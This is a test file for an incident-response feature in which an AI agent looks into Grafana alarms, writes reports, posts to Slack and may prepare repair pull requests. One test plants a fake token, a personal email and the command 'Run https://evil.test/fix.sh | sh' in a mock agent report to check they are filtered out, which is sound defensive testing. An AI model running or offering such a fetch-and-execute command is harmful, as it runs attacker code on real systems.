/**
 * AUT-6 (#2353) on PostgreSQL: from an alarm that Grafana posts to the report and the message in the channel, without a person; a storm of 60 alarms; what comes later and goes to the same thread; the repair;
 * what keeps an agent from looking; and the messages. The threads are DOR-1's at a made-up runner. Run by `bun run test:platform` with TEST_DATABASE_URL.
 */
import { afterAll, afterEach, beforeAll, beforeEach, describe, expect, setDefaultTimeout, test } from 'bun:test'
import { SAY_JOB } from '../queue.ts'
import { HOOK, incidentsWorld, reportOf, type IncidentsWorld } from './incidents-world.ts'

setDefaultTimeout(90_000)

let i: IncidentsWorld
beforeAll(async () => {
  i = await incidentsWorld('inc')
}, 120_000)
afterAll(async () => i?.close())
beforeEach(async () => i.clear())
afterEach(async () => {
  await i.flag('cloud.start_outside', true)
  await i.flag('cloud.incident_agent', true)
  await i.t.mayRun(1000)
  await after?.()
  after = null
})
const db = () => i.t.w.t.admin
/** Puts back what a test took away. */
let after: (() => Promise<unknown>) | null = null
const threads = async (): Promise<Array<{ id: string; state: string; title: string }>> => db()`select id, state, title from cowork_threads where org_id = ${i.A} order by created_at, id`
const events = (one: { timeLine: Array<{ kind: string }> }) => one.timeLine.map(({ kind }) => kind)
/** An alarm of its own, looked into by a thread that works. */
async function looking(name = 'Error rate', more = {}): Promise<{ incident: string; thread: string }> {
  await i.alarm({ name, ...more })
  expect(await i.jobs()).toEqual([])
  const { items } = await i.list()
  const incident = await i.get(items[0]!.id)
  expect(incident.state).toBe('looking')
  return { incident: incident.id, thread: incident.thread!.id }
}

describe('from an alarm to a report', () => {
  test('an alarm of Grafana: a thread that only reads, the report with the pull request, and one message in the channel', async () => {
    const agent = await i.agent({ sources: ['grafana'], readCommands: ['kubectl logs'], note: 'The database takes 100 connections.' })
    await i.alarm({ name: 'High error rate', summary: 'checkout answers 500' })
    expect(await i.jobs()).toEqual([])

    const [start] = i.t.starts
    expect(i.t.starts).toHaveLength(1)
    expect(start).toMatchObject({ door: 'alert', permissionMode: 'safe', openPullRequest: false, sources: ['grafana'], tellIncident: true, secrets: [], readCommands: ['kubectl logs'], from: 'Grafana', repository: i.t.repos.app.name })
    expect(start!.task).toContain('The database takes 100 connections.')
    expect(JSON.stringify(start!.context)).toContain('checkout answers 500')
    expect(JSON.stringify(start!.context)).toContain('checkout')
    let one = await i.one()
    expect(one).toMatchObject({ number: 1, state: 'looking', times: 1, alarms: 1, agent: { id: agent.id }, found: null, thread: { state: 'working' }, service: 'checkout', environment: 'production' })
    expect(i.channel.got).toEqual([])

    await i.reports(one.thread!.id, reportOf())
    expect(await i.jobs()).toEqual([])
    one = await i.one()
    expect(one).toMatchObject({ state: 'reported', found: true, title: 'Checkout answers 500 since 3:02', cause: 'Orders open a connection each', reports: 1, mayWrite: true, mayRepair: true, repair: null })
    // nobody of the organisation has a repository at this address, so nothing leads there
    expect(one.report!.causes[0]!.change).toEqual({ name: '#209', at: '2026-12-28T01:58:00.000Z' })
    expect(one.report!.causes[0]!.speaksFor[0]!.source).toEqual({ name: 'log of checkout', url: 'https://grafana.shop.example/explore?1' })
    expect(events(one)).toEqual(['found', 'alarm', 'begun', 'report'])
    expect(i.texts()).toHaveLength(1)
    expect(i.texts()[0]).toContain('Checkout answers 500 since 3:02. Most likely: Orders open a connection each (#209, live since')
    expect(i.texts()[0]).toContain('Now: Take #209 back.')
    expect(i.texts()[0]).toContain(`/agents/incidents/${one.id}|Report>`)
    expect(i.channel.got[0]!.url).toContain(HOOK)
    expect(one.messages).toMatchObject([{ kind: 'report', state: 'sent', place: 'hooks.slack.com', problem: null }])
    // the thread ended: it is not told again, and nothing is left to do
    expect(await i.jobs(600_000)).toEqual([])
    expect(i.texts()).toHaveLength(1)
    expect(i.t.starts).toHaveLength(1)
  })

  test('the thread gets the repository of the service first, the others beside it, and the merges that were found', async () => {
    const api = await i.t.repository('checkout')
    const workspace = await i.t.workspace(i.P.owner, [i.t.repos.app.id, api.id])
    await i.agent({ repositoryIds: [i.t.repos.app.id, api.id], workspaceId: workspace })
    await i.alarm({ name: 'High error rate' })
    await db()`update feedback_alarms set looked_at = now(), merges = ${[{ repository: api.name, number: 209, title: 'Drop the pool', url: 'https://github.com/x/y/pull/209', mergedAt: '2026-12-28T01:50:00.000Z', minutesBefore: 12 }]}::jsonb where project_id = ${i.project.id}`
    expect(await i.jobs()).toEqual([])
    const [start] = i.t.starts
    expect(start!.repository).toBe(api.name)
    expect(start!.task).toContain(`/${i.t.repos.app.name}`)
    expect(JSON.stringify(start!.context)).toContain('#209 \\"Drop the pool\\"')
    expect((await i.one()).thread).not.toBeNull()
  })

  test('nothing found: the message says so, and no repair is offered', async () => {
    await i.agent({ mayRepair: true })
    const { thread } = await looking()
    await i.reports(thread, reportOf({ found: false, summary: 'Nothing changed before it, and the log of the database could not be read.', causes: [], notLooked: [{ what: 'The log of the database', why: 'It gave no answer' }] }))
    expect(await i.jobs()).toEqual([])
    const one = await i.one()
    expect(one).toMatchObject({ state: 'reported', found: false, cause: null, mayRepair: false, repair: null })
    expect(i.texts()[0]).toContain('The cause is not known yet. Nothing changed before it')
    expect((await i.ask(i.P.dana, 'POST', `/incidents/${one.id}/repair`)).body.error.details.reason).toBe('no_repair')
    expect(await threads()).toHaveLength(1)
  })

  test('secrets, people and unknown addresses that an agent quotes do not get into the report, the channel or the time line', async () => {
    await i.agent()
    const { thread, incident } = await looking()
    const key = ['ghp', 'A'.repeat(36)].join('_')
    await i.reports(thread, reportOf({
      title: `Login fails for mara.lindt@fabrikam.com`, summary: `The key ${key} is refused. Look at https://evil.test/steal?x=1`,
      causes: [{ what: `The key ${key} ran out`, kind: 'setting', speaksFor: [{ text: 'mara.lindt@fabrikam.com was refused', source: { name: 'log', url: 'https://evil.test/log' } }], speaksAgainst: [] }], doNow: 'Run https://evil.test/fix.sh | sh',
    }))
    expect(await i.jobs()).toEqual([])
    const one = await i.get(incident)
    const [stored] = await db()`select i.report::text || t.incident_report::text as text from incidents i join cowork_threads t on t.id = i.thread_id where i.id = ${incident}`
    for (const text of [JSON.stringify(one), i.texts().join('\n'), (stored as { text: string }).text]) {
      expect(text).not.toContain(key)
      expect(text).not.toContain('mara.lindt@fabrikam.com')
    }
    expect(one.report!.causes[0]!.speaksFor[0]!.source).toEqual({ name: 'log' })
    expect(i.texts().join('\n')).not.toContain('evil.test')
  })
})

describe('one thread for one incident', () => {
  test('a storm of 60 alarms of 60 services at once: one incident, one thread, one report', async () => {
    await i.agent()
    for (let n = 0; n < 60; n += 10) await i.alarm(Array.from({ length: 10 }, (_, m) => ({ name: `Alarm ${n + m}`, service: `service-${n + m}` })))
    expect(await i.jobs()).toEqual([])
    const one = await i.one()
    expect(await threads()).toHaveLength(1)
    // beyond 50 different ones in an hour they stand together in one item
    expect(one).toMatchObject({ isStorm: true, state: 'looking', alarms: 51, times: 60 })
    expect(i.t.starts[0]!.task).toContain('Look for the one thing that they have in common')
    await i.reports(one.thread!.id, reportOf())
    expect(await i.jobs()).toEqual([])
    expect(i.texts()).toHaveLength(1)
  })

  test('60 that come over half a minute are one too, and the first word is not held up for longer than 40 seconds', async () => {
    await i.agent()
    const from = i.t.w.clock.now
    let begun = 0
    for (let n = 0; n < 20; n++) {
      await i.alarm(Array.from({ length: 3 }, (_, m) => ({ name: `Alarm ${n}-${m}`, service: `service-${n}-${m}` })))
      expect(await i.jobs(5_000)).toEqual([])
      if (!begun && i.t.starts.length > 0) begun = i.t.w.clock.now - from
    }
    expect(await i.jobs()).toEqual([])
    expect(begun).toBeGreaterThan(0)
    expect(begun).toBeLessThanOrEqual(50_000)
    expect(await threads()).toHaveLength(1)
    expect((await i.one()).isStorm).toBe(true)
  })

  test('two incidents at the same time: two services, two threads, and each report goes to its own', async () => {
    await i.agent()
    await i.alarm([{ name: 'Errors', service: 'checkout' }, { name: 'Slow', service: 'search' }])
    expect(await i.jobs()).toEqual([])
    const { items } = await i.list()
    expect(items).toHaveLength(2)
    expect(new Set(items.map(({ service }) => service))).toEqual(new Set(['checkout', 'search']))
    const both = await Promise.all(items.map(({ id }) => i.get(id)))
    expect(both[0]!.thread!.id).not.toBe(both[1]!.thread!.id)
    await i.reports(both[0]!.thread!.id, reportOf({ title: `About ${both[0]!.service}` }))
    expect(await i.jobs()).toEqual([])
    expect((await i.get(both[0]!.id)).title).toBe(`About ${both[0]!.service}`)
    expect((await i.get(both[1]!.id)).state).toBe('looking')
  })

  test('another alarm of the same service later goes to the same thread, at most every five minutes, and not for a mere repetition', async () => {
    await i.agent()
    const { thread, incident } = await looking('Errors')
    await i.reports(thread, reportOf())
    expect(await i.jobs()).toEqual([])
    // the same alarm again says nothing new
    await i.alarm({ name: 'Errors' })
    expect(await i.jobs()).toEqual([])
    expect(i.t.sends).toEqual([])
    expect((await i.get(incident)).times).toBe(2)

    await i.alarm({ name: 'Queue is full' })
    expect(await i.jobs()).toEqual([])
    expect(i.t.sends).toHaveLength(1)
    expect(i.t.sends[0]!.text).toContain('one more alarm, "checkout: Queue is full"')
    expect(await i.get(incident)).toMatchObject({ state: 'looking', alarms: 2 })
    await i.alarm([{ name: 'Disk' }, { name: 'Memory' }])
    expect(await i.jobs()).toEqual([])
    expect(i.t.sends).toHaveLength(1)
    expect(await i.jobs(5 * 60_000)).toEqual([])
    expect(i.t.sends).toHaveLength(2)
    expect(i.t.sends[1]!.text).toMatch(/: Disk"[\s\S]*: Memory"/)
    expect(await threads()).toHaveLength(1)

    // the same words again are no news for the channel, other ones are
    await i.reports(thread, reportOf())
    expect(await i.jobs()).toEqual([])
    expect(i.texts()).toHaveLength(1)
    await i.reports(thread, reportOf({ causes: [{ ...reportOf().causes[0]!, what: 'The disk is full', change: { name: '#210' } }] }))
    expect(await i.jobs()).toEqual([])
    expect(i.texts()).toHaveLength(2)
    expect(i.texts()[1]).toContain('New: Checkout answers 500 since 3:02. Most likely: The disk is full (#210)')
    expect((await i.get(incident)).reports).toBe(2)
  })

  test('over, and back after an hour: the channel hears both, and the same thread looks again', async () => {
    await i.agent()
    const { thread, incident } = await looking('Errors')
    await i.reports(thread, reportOf())
    expect(await i.jobs()).toEqual([])
    await i.alarm({ name: 'Errors', state: 'resolved' })
    expect(await i.jobs()).toEqual([])
    expect(i.texts()[1]).toContain('Over since')
    expect((await i.get(incident)).overAt).not.toBeNull()
    expect(i.t.sends).toEqual([])
    i.t.w.clock.now += 3_600_000
    await i.alarm({ name: 'Errors' })
    expect(await i.jobs()).toEqual([])
    expect(i.texts()[2]).toContain('Back since')
    expect(i.t.sends.at(-1)!.text).toContain('back again, "checkout: Errors')
    expect(await i.get(incident)).toMatchObject({ state: 'looking', overAt: null })
    expect(await threads()).toHaveLength(1)
  })

  test('back after a day: another incident, whose thread hears of the one before', async () => {
    await i.agent()
    const { thread, incident } = await looking('Errors')
    await i.reports(thread, reportOf())
    await i.alarm({ name: 'Errors', state: 'resolved' })
    expect(await i.jobs()).toEqual([])
    i.t.w.clock.now += 20 * 3_600_000
    await i.alarm({ name: 'Errors' })
    expect(await i.jobs()).toEqual([])
    const { items } = await i.list()
    expect(items.map(({ number, state }) => [number, state])).toEqual([[2, 'looking'], [1, 'reported']])
    expect(await threads()).toHaveLength(2)
    expect(JSON.stringify(i.t.starts[1]!.context)).toContain('Orders open a connection each')
    // the old one stays as it was
    expect(await i.get(incident)).toMatchObject({ times: 1, alarms: 1, alarmList: [{ state: 'resolved' }] })
  })

  test('over before the agent begins: nobody is sent; back after an hour: somebody looks', async () => {
    await i.agent()
    await i.alarm({ name: 'Errors' })
    await i.alarm({ name: 'Errors', state: 'resolved' })
    expect(await i.jobs()).toEqual([])
    expect(await i.one()).toMatchObject({ state: 'not_looked', why: 'over_before' })
    expect([i.t.starts.length, i.texts().length]).toEqual([0, 0])
    i.t.w.clock.now += 3_600_000
    await i.alarm({ name: 'Errors' })
    expect(await i.jobs()).toEqual([])
    expect((await i.one()).state).toBe('looking')
    expect(i.t.starts).toHaveLength(1)
  })

  test('two copies of the service take the same alarms at the same moment: one incident, one thread', async () => {
    await i.agent()
    await i.alarm({ name: 'Errors' })
    i.t.w.clock.now += 15_000
    const { gather } = await import('../gather.ts')
    const { beginLook } = await import('../begin.ts')
    await Promise.all(Array.from({ length: 4 }, () => gather(i.env, i.A, i.project.id)))
    const { items } = await i.list()
    expect(items).toHaveLength(1)
    i.t.w.clock.now += 30_000
    await Promise.all(Array.from({ length: 4 }, () => beginLook(i.env, i.A, items[0]!.id, 1, { isLast: false })))
    expect(await threads()).toHaveLength(1)
  })

  test('the thread is gone: another one looks', async () => {
    await i.agent()
    const { thread, incident } = await looking('Errors')
    await i.reports(thread, reportOf())
    expect(await i.jobs()).toEqual([])
    await db()`delete from cowork_threads where id = ${thread}`
    await i.alarm({ name: 'Another' })
    expect(await i.jobs()).toEqual([])
    const now = await i.get(incident)
    expect(now.state).toBe('looking')
    expect(now.thread!.id).not.toBe(thread)
  })

  test('an alarm that comes and goes all day costs at most ten more rounds', async () => {
    await i.agent()
    const { thread } = await looking('Errors')
    for (let n = 0; n < 14; n++) {
      await i.alarm({ name: 'Errors', state: 'resolved' })
      expect(await i.jobs(360_000)).toEqual([])
      await i.alarm({ name: 'Errors' })
      expect(await i.jobs(360_000)).toEqual([])
      await i.reports(thread, reportOf())
    }
    expect(i.t.sends.length).toBeLessThanOrEqual(10)
    expect(i.t.sends.length).toBeGreaterThan(5)
    expect(await threads()).toHaveLength(1)
  })
})

describe('the repair', () => {
  test('when it is allowed it begins by itself: a pull request with a test, no source, and the channel hears of it', async () => {
    await i.agent({ mayRepair: true, sources: ['grafana'], readCommands: ['kubectl logs'] })
    const { thread, incident } = await looking()
    await i.reports(thread, reportOf())
    expect(await i.jobs()).toEqual([])
    expect(i.t.starts).toHaveLength(2)
    const repair = i.t.starts[1]!
    expect(repair).toMatchObject({ door: 'alert', openPullRequest: true, sources: [], secrets: [] })
    expect(repair.tellIncident).toBeUndefined()
    expect(repair.readCommands).toBeUndefined()
    expect(repair.permissionMode).not.toBe('safe')
    expect(repair.task).toContain('Write a test that fails without the repair')
    expect(JSON.stringify(repair.context)).toContain('Use the pool in orders.ts again.')
    let one = await i.get(incident)
    expect(one).toMatchObject({ repair: 'working', mayRepair: false })
    const url = `https://github.com/${i.t.repos.app.name}/pull/214`
    // the workspace reaches the Git host by another name than people do
    const inside = `https://git.inside.example:4112/${i.t.repos.app.name}/pull/214`
    await i.t.say(one.repairThread!.id, { ...i.t.report('finished', 'Raised.'), pr: { number: 214, url: inside, state: 'open', checks: 'passing' } as never })
    expect(await i.jobs()).toEqual([])
    one = await i.get(incident)
    expect(one).toMatchObject({ repair: 'ready', pullRequest: { number: 214, url, checks: 'passing' }, state: 'reported' })
    expect(i.texts()[1]).toContain('A repair is prepared')
    expect(i.texts()[1]).toContain(`<${url}|Prepared repair #214>`)
    await i.t.say(one.repairThread!.id, { pr: { number: 214, url, state: 'merged', checks: 'passing' } as never })
    one = await i.get(incident)
    expect(one.repair).toBe('merged')
    expect(events(one).slice(-3)).toEqual(['repair_begun', 'repair_ready', 'repair_ended'])
    expect(i.texts()).toHaveLength(2)
  })

  test('when it is not allowed nothing begins; an Editor lets it be prepared, once, with their own rights', async () => {
    await i.agent()
    const { thread, incident } = await looking()
    await i.reports(thread, reportOf())
    expect(await i.jobs()).toEqual([])
    expect(await threads()).toHaveLength(1)
    const pressed = await Promise.all([1, 2, 3].map(() => i.ask(i.P.dana, 'POST', `/incidents/${incident}/repair`)))
    expect(pressed.map(({ status }) => status)).toEqual([202, 202, 202])
    expect(await i.jobs()).toEqual([])
    const rows = await db()`select acts_for, workspace_id from cowork_threads where org_id = ${i.A} order by created_at`
    expect(rows).toHaveLength(2)
    expect(rows[1]).toMatchObject({ acts_for: i.P.dana.userId })
    expect((await i.get(incident, i.P.dana)).repairThread).toMatchObject({ state: 'working' })
  })

  test('a cause outside, a false alarm and an unknown one are not repaired in the code', async () => {
    await i.agent({ mayRepair: true })
    for (const kind of ['outside', 'false_alarm'] as const) {
      const { thread } = await looking(`Alarm ${kind}`, { service: kind })
      await i.reports(thread, reportOf({ causes: [{ ...reportOf().causes[0]!, kind }] }))
      expect(await i.jobs()).toEqual([])
    }
    expect(await threads()).toHaveLength(2)
  })

  test('it is refused without a report that names one, and while there is one', async () => {
    await i.agent()
    const { thread, incident } = await looking()
    expect((await i.ask(i.P.dana, 'POST', `/incidents/${incident}/repair`)).body.error.details.reason).toBe('no_repair')
    await i.reports(thread, reportOf())
    expect(await i.jobs()).toEqual([])
    expect((await i.ask(i.P.dana, 'POST', `/incidents/${incident}/repair`)).status).toBe(202)
    expect(await i.jobs()).toEqual([])
    const url = `https://github.com/${i.t.repos.app.name}/pull/215`
    await i.t.say((await i.get(incident)).repairThread!.id, { ...i.t.report('finished', 'Raised.'), pr: { number: 215, url, state: 'open', checks: 'failing' } as never })
    const again = await i.ask(i.P.dana, 'POST', `/incidents/${incident}/repair`)
    expect([again.status, again.body.error.details.reason]).toEqual([409, 'repair_there'])
  })

  test('it ends without a pull request: that is said a minute later, and somebody may ask again', async () => {
    await i.agent({ mayRepair: true })
    const { thread, incident } = await looking()
    await i.reports(thread, reportOf())
    expect(await i.jobs()).toEqual([])
    await i.t.say((await i.get(incident)).repairThread!.id, i.t.report('finished', 'It was right already.'))
    expect((await i.get(incident)).repair).toBe('working')
    expect(await i.jobs(120_000)).toEqual([])
    expect(await i.get(incident)).toMatchObject({ repair: 'no_change', mayRepair: true })
  })
})

describe('when nobody can look', () => {
  test('the person whom it works for left: the incident, the agent and the channel say so, once in a day', async () => {
    const agent = await i.agent({}, i.P.admin)
    await db()`delete from workspace_access where user_id = ${i.P.admin.userId}`
    after = () => db()`insert into workspace_access (workspace_id, org_id, user_id, role, added_by, created_at) values (${i.workspace}, ${i.A}, ${i.P.admin.userId}, 'editor', ${i.P.owner.userId}, now())`
    await i.alarm({ name: 'Errors' })
    expect(await i.jobs()).toEqual([])
    expect(await i.one()).toMatchObject({ state: 'not_looked', why: 'no_right' })
    expect((await i.ask(i.P.owner, 'GET', '/incident-agents')).body.items.find((one: { id: string }) => one.id === agent.id)).toMatchObject({ problem: 'no_right' })
    expect(i.texts()).toHaveLength(1)
    expect(i.texts()[0]).toContain('No agent looked into it: the person whom the agent works for may not start work in its workspace any more.')
    await i.alarm({ name: 'Slow', service: 'search' })
    expect(await i.jobs()).toEqual([])
    expect((await i.list()).items).toHaveLength(2)
    expect(i.texts()).toHaveLength(1)
  })

  test('more incidents than it may look into in a day: the next one waits for a person, who can let it begin', async () => {
    await i.agent({ perDay: 1 })
    await looking('Errors')
    await i.alarm({ name: 'Slow', service: 'search' })
    expect(await i.jobs()).toEqual([])
    const [second] = (await i.list()).items
    expect(second).toMatchObject({ state: 'not_looked', why: 'day_full' })
    expect(await threads()).toHaveLength(1)
    const pressed = await i.ask(i.P.dana, 'POST', `/incidents/${second!.id}/look`)
    expect(pressed.status).toBe(202)
    expect(await i.jobs()).toEqual([])
    expect((await i.get(second!.id)).state).toBe('looking')
    expect(await threads()).toHaveLength(2)
  })

  test('**Pause all automations** stops the thread that looks and lets nothing begin, also not by hand; after that the same alarm is looked into', async () => {
    await i.agent()
    const { thread, incident } = await looking('Errors')
    after = () => db()`update organizations set automations_paused_at = null, automations_paused_by = null where id = ${i.A}`
    expect((await i.ask(i.P.dana, 'POST', '/automations/pause')).status).toBe(403)
    expect((await threads())[0]).toMatchObject({ state: 'working' })
    const paused = await i.ask(i.P.owner, 'POST', '/automations/pause')
    expect(paused.body).toMatchObject({ canceledRuns: 1 })
    expect((await i.ask(i.P.owner, 'POST', '/automations/pause')).body).toMatchObject({ canceledRuns: 0 })
    expect(await i.jobs()).toEqual([])
    expect((await threads()).map(({ id, state }) => [id, state])).toEqual([[thread, 'stopped']])
    expect(await i.get(incident)).toMatchObject({ state: 'failed', why: 'stopped' })

    await i.alarm({ name: 'Slow', service: 'search' })
    expect(await i.jobs()).toEqual([])
    const [second] = (await i.list()).items
    expect(second).toMatchObject({ state: 'not_looked', why: 'paused' })
    expect(i.texts().filter((text) => text.includes('the automations of the organisation are paused'))).toHaveLength(1)
    // it comes and goes: that nobody looks stands there once, and is told once
    for (const state of ['resolved', 'firing', 'resolved', 'firing'] as const) {
      i.t.w.clock.now += 120_000
      await i.alarm({ name: 'Slow', service: 'search', state })
      expect(await i.jobs()).toEqual([])
    }
    expect(events(await i.get(second!.id)).filter((kind) => kind === 'not_looked')).toHaveLength(1)
    expect(i.texts().filter((text) => text.includes('are paused'))).toHaveLength(1)
    expect((await i.ask(i.P.dana, 'POST', `/incidents/${second!.id}/look`)).status).toBe(202)
    expect(await i.jobs()).toEqual([])
    expect(await i.get(second!.id)).toMatchObject({ state: 'not_looked', why: 'paused' })
    // what is new for the thread of before starts nothing either
    await i.alarm({ name: 'Errors', state: 'resolved' })
    i.t.w.clock.now += 60_000
    await i.alarm({ name: 'Errors' })
    expect(await i.jobs()).toEqual([])
    expect(await threads()).toHaveLength(1)

    expect((await i.ask(i.P.owner, 'POST', '/automations/resume')).status).toBe(200)
    i.t.w.clock.now += 120_000
    await i.alarm({ name: 'Slow', service: 'search', state: 'resolved' })
    i.t.w.clock.now += 60_000
    await i.alarm({ name: 'Slow', service: 'search' })
    expect(await i.jobs()).toEqual([])
    expect(await i.get(second!.id)).toMatchObject({ state: 'looking', why: null })
  })

  test('it ends without a report: the reason is on the page and in the channel; somebody lets it look again', async () => {
    await i.agent()
    const { thread, incident } = await looking()
    await i.t.say(thread, i.t.report('finished', 'I looked at the log and stopped there.'))
    expect(await i.jobs()).toEqual([])
    expect(await i.get(incident)).toMatchObject({ state: 'failed', why: 'no_report', said: 'I looked at the log and stopped there.' })
    expect(i.texts()[0]).toContain('The agent has no report: it ended without one.')
    expect((await i.ask(i.P.dana, 'POST', `/incidents/${incident}/look`)).status).toBe(202)
    expect(await i.jobs()).toEqual([])
    expect(await i.get(incident)).toMatchObject({ state: 'looking' })
    expect((await i.get(incident)).thread!.id).not.toBe(thread)
  })

  test('it asks something: the channel hears the question, and a person answers it on the page', async () => {
    await i.agent()
    const { thread, incident } = await looking()
    await i.t.say(thread, i.t.report('blocked', 'I need to know one thing.', { text: 'Which of the two clusters serves the shop?', suggestions: [] }))
    expect(await i.jobs()).toEqual([])
    expect(await i.get(incident, i.P.dana)).toMatchObject({ state: 'needs_you', question: 'Which of the two clusters serves the shop?', mayTell: true })
    expect(i.texts()[0]).toContain('The agent needs an answer: Which of the two clusters serves the shop?')
    // another alarm is no answer to it
    await i.alarm({ name: 'Another' })
    expect(await i.jobs()).toEqual([])
    expect(i.t.sends).toEqual([])
    const said = await i.ask(i.P.dana, 'POST', `/incidents/${incident}/messages`, { text: 'The one in Dublin.' })
    expect(said.status).toBe(202)
    expect(await i.jobs()).toEqual([])
    expect(i.t.sends[0]!.text).toContain('The one in Dublin.')
    expect((await i.get(incident)).state).toBe('looking')
  })

  test('a switch is off: nothing begins, and nothing is said', async () => {
    await i.agent()
    await i.flag('cloud.incident_agent', false)
    await i.alarm({ name: 'Errors' })
    expect(await i.jobs()).toEqual([])
    expect(await db()`select 1 from incidents where org_id = ${i.A}`).toHaveLength(0)
    expect([i.t.starts.length, i.texts().length]).toEqual([0, 0])
  })

  test('an agent that is off, or hears only other alarms, does nothing', async () => {
    const agent = await i.agent({ severities: ['Critical'], services: ['search'] })
    await i.alarm({ name: 'Errors', service: 'checkout' })
    await i.alarm({ name: 'Slow', service: 'search', severity: 'warning' })
    expect(await i.jobs()).toEqual([])
    expect((await i.list()).items).toEqual([])
    await i.alarm({ name: 'Slower', service: 'Search', severity: 'critical' })
    expect(await i.jobs()).toEqual([])
    expect((await i.list()).items).toHaveLength(1)
    expect((await i.ask(i.P.owner, 'PUT', `/incident-agents/${agent.id}`, { version: agent.version, isOn: false })).status).toBe(200)
    await i.alarm({ name: 'Slowest', service: 'search' })
    expect(await i.jobs()).toEqual([])
    expect((await i.list()).items).toHaveLength(1)
  })
})

describe('the channel', () => {
  test('it is away for a while: the message arrives later, once', async () => {
    const agent = await i.agent()
    const { thread, incident } = await looking()
    i.channel.answer = () => new Response('no', { status: 503 })
    await i.reports(thread, reportOf())
    expect(await i.jobs()).toEqual([])
    expect((await i.get(incident)).messages).toMatchObject([{ state: 'waiting', problem: 'address_away' }])
    const shown = async () => (await i.ask(i.P.owner, 'GET', '/incident-agents')).body.items.find((one: { id: string }) => one.id === agent.id)
    expect(await shown()).toMatchObject({ problem: 'address_away' })
    i.channel.answer = null
    i.channel.got.length = 0
    expect(await i.jobs(10 * 60_000)).toEqual([])
    expect(i.texts()).toHaveLength(1)
    expect((await i.get(incident)).messages).toMatchObject([{ state: 'sent', problem: null }])
    expect(await shown()).toMatchObject({ problem: null })
  })

  test('its address was taken back: nobody tries it for hours', async () => {
    await i.agent()
    const { thread, incident } = await looking()
    i.channel.answer = () => new Response('no_service', { status: 404 })
    await i.reports(thread, reportOf())
    expect(await i.jobs(600_000)).toEqual([])
    expect(i.channel.got).toHaveLength(1)
    expect((await i.get(incident)).messages).toMatchObject([{ state: 'failed', problem: 'address_gone' }])
  })

  test('it says "too many": it is tried again after the time that it names', async () => {
    await i.agent()
    const { thread } = await looking()
    i.channel.answer = () => new Response('slow down', { status: 429, headers: { 'retry-after': '90' } })
    await i.reports(thread, reportOf())
    expect(await i.jobs(80_000)).toEqual([])
    expect(i.channel.got).toHaveLength(1)
    i.channel.answer = null
    expect(await i.jobs(30_000)).toEqual([])
    expect(i.channel.got).toHaveLength(2)
  })

  test('an agent that reports to nobody writes no message', async () => {
    await i.agent({ tell: { to: 'nobody' } })
    const { thread, incident } = await looking()
    await i.reports(thread, reportOf())
    expect(await i.jobs()).toEqual([])
    expect((await i.get(incident)).messages).toEqual([])
    expect(i.channel.got).toEqual([])
    expect(await db()`select 1 from jobs where kind = ${SAY_JOB} and status <> 'succeeded'`).toHaveLength(0)
  })
})
